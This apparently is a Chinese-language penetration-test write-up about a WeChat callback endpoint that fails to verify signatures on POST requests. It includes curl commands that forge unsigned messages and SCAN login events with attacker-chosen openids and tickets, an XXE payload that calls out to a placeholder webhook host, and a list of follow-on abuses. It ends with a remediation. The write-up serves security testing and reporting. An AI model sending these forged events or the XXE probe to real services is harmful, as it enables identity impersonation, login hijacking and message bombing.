# 微信回调 POST 侧未校验签名，可匿名伪造消息/事件

## 原理
微信服务器回调的两个方向校验方式不同：
- **GET**（公众号后台配置 URL 时的接入校验）：`signature = sha1(sort(token, timestamp, nonce))`，必须回显 `echostr`。
- **POST**（真实消息/事件推送）：同样带 `signature/timestamp/nonce` 查询参数，业务端应复算比对。

若实现只做了 GET 的 echostr 校验、POST 分支直接 `read body → XML 解析 → 分发 handler`，任何人不带签名即可投递事件，把 `FromUserName`(openid)、`EventKey`(sceneId/二维码参数)、`Ticket` 注入业务链（扫码登录、关注绑定、模板消息触发等）。

## 前置条件
- 目标 443 可达，`/wechat/api` 路由存在
- 无需任何签名、账号

## 复现步骤

### 1. 先证明 GET 侧有校验（基线）
```bash
curl -sk -i 'https://<TARGET>/wechat/api?signature=abc&timestamp=1700000000&nonce=123&echostr=ECHO'
```
判据：返回 200 但 body **不是** `ECHO`（或直接 4xx/错误串）→ GET 侧确实在校验签名。若原样回显 ECHO，说明连 GET 侧都无校验（更严重，可直接登记）。

### 2. POST 侧匿名投递普通 text 消息
```bash
curl -sk -i -X POST 'https://<TARGET>/wechat/api' \
  -H 'Content-Type: text/xml' \
  --data-binary '<xml><ToUserName><![CDATA[gh_test123]]></ToUserName><FromUserName><![CDATA[o_test_user_1]]></FromUserName><CreateTime>1700000000</CreateTime><MsgType><![CDATA[text]]></MsgType><Content><![CDATA[hello]]></Content><MsgId>1234567890123456</MsgId></xml>'
```
判据：`HTTP 200` + body 空（或 XML 回复）。**注意 URL 上不带任何 signature/timestamp/nonce。**

### 3. 投递 SCAN 事件（扫码登录/绑定的典型入口）
```bash
curl -sk -i -X POST 'https://<TARGET>/wechat/api' \
  -H 'Content-Type: text/xml' \
  --data-binary '<xml><ToUserName><![CDATA[gh_test123]]></ToUserName><FromUserName><![CDATA[o_attacker_openid]]></FromUserName><CreateTime>1700000000</CreateTime><MsgType><![CDATA[event]]></MsgType><Event><![CDATA[SCAN]]></Event><EventKey><![CDATA[123456789]]></EventKey><Ticket><![CDATA[forged_ticket_abc]]></Ticket></xml>'
```
判据：同样 200。若目标有扫码登录，此处即可控制 sceneId/openid。

### 4. 归因对照（排除"什么都在 500"）
```bash
curl -sk -i -X POST 'https://<TARGET>/wechat/api' -H 'Content-Type: application/json' -d '{}'
```
判据：返回 `500 Internal Server Error`。有对照才能说明第 2/3 步的 200 是"进入解析/路由成功"而非兜底。

### 5. 顺手验 XXE（多数已被拦，但值得一打）
```bash
curl -sk -i -X POST 'https://<TARGET>/wechat/api' -H 'Content-Type: text/xml' \
  --data-binary '<?xml version="1.0"?><!DOCTYPE xml [<!ENTITY xxe SYSTEM "https://<your-webhook>/xxe-test-1">]><xml><ToUserName><![CDATA[gh_test]]></ToUserName><FromUserName><![CDATA[o_x]]></FromUserName><CreateTime>1700000000</CreateTime><MsgType><![CDATA[text]]></MsgType><Content>&xxe;</Content></xml>'
```
判据：500 + webhook 回调 0 → 外部实体已禁用，XXE 不通（本类目标常见结论，写清楚更省后人时间）。

## 判据汇总
| 步骤 | 期望 | 含义 |
|---|---|---|
| GET echostr | 不回显 | 签名校验做了，但只做在 GET |
| POST text（无签名） | 200 空 body | POST 分支不校验签名 |
| POST SCAN（无签名） | 200 | 事件注入面打开 |
| POST 空 JSON | 500 | 200 是解析成功而非兜底 |
| XXE 外连 | 0 回调 | 解析器禁外部实体 |

## 可利用面（往下推）
- **openid 伪造**：若业务用 `FromUserName` 直接当身份（关注即注册、openid→用户映射），可伪造他人身份触发绑定/解绑
- **EventKey(sceneId) 注入**：扫码登录链路若以 sceneId 作为会话票据，可提前占用/抢占票据
- **Ticket 注入**：换取二维码 ticket 的流程若回查微信 API，伪造 ticket 会造成 SSRF 到 api.weixin.qq.com（可用作盲打外连判据）
- **模板消息/客服消息触发**：伪造事件触发后台发消息，形成短信/消息轰炸通道

## 失败/常见原因
| 现象 | 原因 |
|---|---|
| POST 也返回 401/403/400 | 已修：POST 分支加了签名校验（比对 sha1 并拒绝） |
| 返回 200 但是微信官方错误 XML | 服务端把请求转发给微信校验，属间接校验 |
| 全部 500 | 路由存在但上游解析器异常；换 Content-Type `application/xml` 或去掉 XML 声明重试 |
| 404 / SPA 页 | 回调路径不是 `/wechat/api`，看前端/nginx 配置或试 `/wx/api`、`/wechat/callback`、`/api/wechat` |
| GET 也不校验 | 直接升级登记，说明整个回调无鉴权 |

## 修复口径（给报告用）
POST 分支必须与 GET 共用校验：`sha1(sorted([token, timestamp, nonce]))` 与 `signature` 比对，不通过直接 403，且不进入 XML 解析。